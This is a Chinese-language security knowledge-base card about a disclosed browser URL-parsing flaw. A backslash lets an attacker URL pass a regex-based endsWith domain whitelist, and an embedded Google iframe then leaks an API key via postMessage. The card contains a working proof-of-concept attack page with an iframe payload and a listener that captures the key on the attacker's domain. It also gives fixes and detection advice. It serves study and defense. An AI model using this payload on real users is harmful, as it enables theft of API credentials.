---
id: web-generic-url-backslash-authority-whitelist-bypass-postmessage-leak
title: URL authority 解析差异绕过域白名单：校验正则只把 /?# 当权限终止符而浏览器把反斜杠当斜杠，https://attacker\.trusted.com 通过 endsWith 后缀校验后 postMessage 把敏感数据发给攻击者域
type: scenario
domain: web
path: web/generic
technique: url-backslash-authority-parser-differential-postmessage-leak
tags:
- url-parser
- parser-differential
- whitelist-bypass
- postmessage
- domain-validation
- browser
- sensitive-data-leak
- closure-library
- frontend
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1208
  verified_at: '2026-12-14T02:54:22+08:00'
  notes: 已对照原文全文与全部 7 张图片核对：henhouse iframe 的 pb 参数父域校验、白名单伪代码、magicRegex 提取 authority、全字符 fuzz 仅反斜杠在两侧解析不一致、Chromium IsAuthorityTerminator/IsURLSlash 源码、iframe 窃取 API key 的 PoC、Closure Library 修复提交（authority 终止前瞻加入反斜杠）均与原文及截图一致。原文未给受影响版本，未填 affected_versions 正确。dedup 首次运行仅返回 related 候选（开放重定向解析歧义卡、Python SSRF 反斜杠卡等），sink 与场景不同，非同一利用链；后续运行遇索引锁空结果属已知偶发。无 source 字段、无比赛名。
url: /docs/web/generic/web-generic-url-backslash-authority-whitelist-bypass-postmessage-leak/
draft: false
kb_aliases:
- 反斜杠绕过域检测
- URL authority 解析差异
- getAuthorityFromMagicRegex 绕过
- endsWith 域白名单绕过
- postMessage 域校验绕过
- 嵌入 iframe 窃取 API key
- Closure uri splitRe_ 解析差异
---

## 一句话结论

当前端先用正则从 URL 中提取 authority（域名）再对结果做 `endsWith(".trusted.com")` 之类后缀白名单时，可利用浏览器把反斜杠 `\` 当作斜杠、在 `\` 处终止 authority，而该正则只把 `/`、`?`、`#` 当终止符的解析差异：构造 `https://attacker.example\.trusted.com` 让校验看到"以 .trusted.com 结尾"而浏览器实际主机仍是 `attacker.example`，随后组件按"白名单域"把 postMessage 发往该地址，敏感数据（原文为 Gmail API key / OAuth client ID）实际投递到攻击者页面。

## 原理

- **场景组件**：Google 文档站把一个叫 henhouse 的应用嵌入 iframe 生成 API key。iframe URL 的 `pb[4]` 参数指定父域，组件把生成的 API key 通过 `postMessage` 发回该域，发送前做域白名单校验；直接填攻击者域会被拒绝（报 "Henhouse widget is not whitelisted for this origin"）。
- **白名单逻辑**（逆向混淆 JS 后的伪代码）：先精确匹配白名单列表（`developers.google.com`、`console.cloud.google.com` 等），不中则用 `getAuthorityFromMagicRegex(domainURL)` 提取 authority，再 `endsWith('.corp.google.com')` 或 `endsWith('.c.googlers.com')`。
- **校验侧正则的终止符集合**：`getAuthorityFromMagicRegex` 用一条 RFC 3986 风格的大正则取第 3 组作为 authority，authority 部分为 `([^/#?]*?)` 并以 `(?=[/#?]|$)` 前瞻结束——即只有 `/`、`?`、`#` 或字符串结尾才会终止 authority，反斜杠 `\` 被当作普通字符包含在 authority 内。
- **浏览器侧的终止符集合**：Chromium `url_parse.cc` 中 `IsAuthorityTerminator(ch) = IsURLSlash(ch) || ch == '?' || ch == '#'`，而 `IsURLSlash(ch) = ch == '/' || ch == '\\'`——反斜杠与正斜杠等价，在 `\` 处结束 authority（WHATWG URL 对特殊 scheme 同样把 `\` 归一化为 `/`）。Chrome、Firefox、Safari 均如此。
- **差异点**：`https://attacker.example\.trusted.com` 在校验正则眼里 authority 是 `attacker.example\.trusted.com`（以 `.trusted.com` 结尾，通过 endsWith）；在浏览器眼里 host 是 `attacker.example`，origin 是 `https://attacker.example`。
- **为什么能泄露数据**：`postMessage(data, targetOrigin)` 的 targetOrigin 由浏览器按自身解析器归一化，`https://attacker.example\.trusted.com` 被解析为 origin `https://attacker.example`，于是消息实际投递给攻击者页面——校验器看到的域和消息实际到达的域不是同一个。
- **为什么其他字符不行**：对 ASCII 全字符 fuzz 后，只有 `/`、`?`、`#`、`\` 能让浏览器在字符处终止 authority；其中 `/`、`?`、`#` 同样会终止校验正则的 authority（截断后不再以受信后缀结尾），只有 `\` 在两侧行为不一致，是唯一可组合的字符。
- **影响面**：该正则来自 Closure Library 的 `goog.uri.utils.splitRe_`，被 Google Cloud Console、Actions Console、YouTube Studio、myaccount.google.com、部分安卓应用甚至 corp 登录页复用；任何基于它做"endsWith 域后缀校验"的逻辑都有同类绕过。官方修复即在该正则的 authority 终止前瞻中加入反斜杠：`(?=[/#?]|$)` → `(?=[\\/#?]|$)`。

## 触发条件

- 前端存在"从 URL/参数取域或 URL → 正则提取 authority → endsWith/后缀白名单 → 按该校验结果 postMessage、跳转或加载资源"的逻辑。
- 浏览器会把 `\` 归一化为 `/` 并在 `\` 处终止 authority（Chrome/Firefox/Safari 均满足）。
- 攻击者能控制被校验的 URL 参数值（原文为可嵌入的 iframe 组件的 `pb[4]` 父域参数）。
- 组件会在校验通过后把敏感数据（API key、OAuth client ID、token 等）发送/渲染到该域。

## 利用步骤

1. 找到接收域/URL 参数并做白名单校验的前端组件，确认其可被攻击者页面嵌入或触发（原文为嵌入文档站的 henhouse iframe）。
2. 逆向校验逻辑，确认 authority 提取方式（正则分组）与后缀匹配方式（endsWith）。
3. 构造 `https://<攻击者域>\<受信后缀>`：校验正则提取的 authority 以受信后缀结尾而浏览器 host 为攻击者域。
4. 在攻击页面嵌入组件并监听 `message` 事件；组件生成/读取敏感数据后按"白名单域"发出 postMessage。
5. 浏览器把 targetOrigin 归一化为攻击者 origin，消息到达攻击页，脚本读取 `d.data` 中的 API key / client ID。

## PoC

解析差异（JS 控制台验证）：

```javascript
// 校验侧正则（原文中的 getAuthorityFromMagicRegex）
var magicRegex = /^(?:([^:/?#.]+):)?(?:\/\/(?:([^/?#]*)@)?([^/#?]*?)(?::([0-9]+))?(?=[/#?]|$))?([^?#]+)?(?:\?([^#]*))?(?:#([\s\S]*))?$/;

"https://user:pass@xdavidhu.me\\test.corp.google.com:8080/path?p=v#h".match(magicRegex)[3];
// => "xdavidhu.me\\test.corp.google.com"  以 .corp.google.com 结尾，endsWith 通过

new URL("https://user:pass@xdavidhu.me\\test.corp.google.com:8080/path?p=v#h");
// => hostname: "xdavidhu.me", origin: "https://xdavidhu.me"  浏览器实际主机是攻击者域
```

字符 fuzz（找出 `\` 与 `/`、`?`、`#` 同样能终止浏览器解析的 authority）：

```javascript
var s = ' !"#$%&\'()*+,-./0123456789:;<=>?@ABCDEFGHIJKLMNOPQRSTUVWXYZ[\\]^_`abcdefghijklmnopqrstuvwxyz{|}~';
for (var i = 0; i < s.length; i++) {
  var string = 'https://xdavidhu.me' + s.charAt(i) + '.corp.google.com';
  try { console.log("[+] " + string + " -> " + new URL(string).hostname); }
  catch { console.log("[!] " + string + " -> ERROR"); }
}
// 命中：/、?、#、\ 均使 hostname 变为 xdavidhu.me；其中只有 \ 不终止校验正则
```

窃取敏感数据的页面（原文 PoC 结构）：

```html
<iframe id="test" src='https://console.developers.google.com/henhouse/?pb=["hh-0","gmail",null,[],"https://xdavidhu.me\\test.corp.google.com",null,[],null,"Create API key",0,null,[],false,false,null,null,null,null,false,null,false,false,null,null,null,null,null,"Quickstart",true,"Quickstart",null,null,false]'></iframe>

<script>
window.addEventListener('message', function (d) {
  console.log(d.data);
  if (d.data[1] == "apikey-credential") {
    var h1 = document.createElement('h1');
    h1.innerHTML = "Your API key: " + d.data[2];
    document.body.appendChild(h1);
  }
});
</script>
```

说明：原文实测受害者在已登录 Google 的浏览器中打开攻击页后，henhouse 在 console.developers.google.com 源下为其项目生成 API key，并因 `pb[4]` 通过后缀校验而把 key postMessage 到攻击者页；漏洞被 Google 评为 P1 并奖励 6000 美元，Closure Library 随后修复。

## 变体与关联

- **同族解析差异**：[[web-generic-open-redirect-url-parser-confusion-bypass]] 汇总了反斜杠、`@`、`?`/`#` 等解析歧义用于开放重定向；本卡的差异点是校验发生在"正则提取 authority + endsWith 后缀白名单"，sink 是 postMessage 目标域导致的敏感数据泄露，而不是浏览器跳转。
- **同原语不同环境**：[[web-generic-ssrf-python-urlparse-urllib3-backslash-bypass]] 是服务端 Python 版——`urlparse` 不把 `\` 当分隔符而 `urllib3` 以 `\` 截断 authority，同样绕过域名后缀白名单，sink 是 SSRF；本卡是浏览器端 JS 正则与 WHATWG URL 解析器之间的同类分歧，sink 是 postMessage 数据投递，可对照理解"校验器与执行器解析口径不一致"这一通用根因。
- **变体**：任何用字符串/正则后缀判断域且随后按该字符串发送数据或加载资源的逻辑（postMessage targetOrigin、CORS origin 白名单、Cookie domain、redirect_uri 校验、Host 头后缀校验）都可能被 `\`、`@`、`?`、`#` 等差异绕过；本卡给的是 `\` + endsWith 这一组合的可复现细节。
- **变体**：目标浏览器对非特殊 scheme 不归一化反斜杠时，可用其他解析差异（userinfo `@`、百分号编码、Unicode）替代；也可与子域控管缺陷组合。
- **关联**：跨域消息安全相关手法见 [[web-generic-browser-extension-postmessage-forged-message]]（伪造消息方向相反：本卡是合法组件把数据发给错误域）。
- **边界**：校验改为先 `new URL()` 解析再对 hostname/origin 精确比较、或在发送前对 targetOrigin 使用解析后的 origin 时失效；组件不嵌入第三方页面或对 postMessage 接收方再做 `event.origin` 校验时攻击链断裂。

## 检测与防御

- **修复**：authority 提取正则的终止字符集合必须包含 `\`（Closure 官方修复为 `(?=[\\/#?]|$)`）；更稳妥的做法是不用正则手工切 URL，而是用标准解析器（`new URL()`）取 `hostname`/`origin` 后做精确白名单比较，并拒绝含反斜杠、userinfo、控制字符的输入。
- **防御**：postMessage 的 targetOrigin 不要直接使用原始字符串，使用解析后的 origin；接收端校验 `event.origin` 是否精确等于受信域；对"后缀匹配"类校验统一做小写化、末尾点去除与反斜杠拒绝。
- **检测**：前端日志/WAF 中关注 URL 或 iframe 参数里出现 `\` 紧跟受信域后缀（如 `\.corp.`、`\.google.com`）、`@`、多重分隔符的请求；对 postMessage 发送目标域与页面白名单不一致的行为告警；对第三方嵌入组件的外发数据做审计。
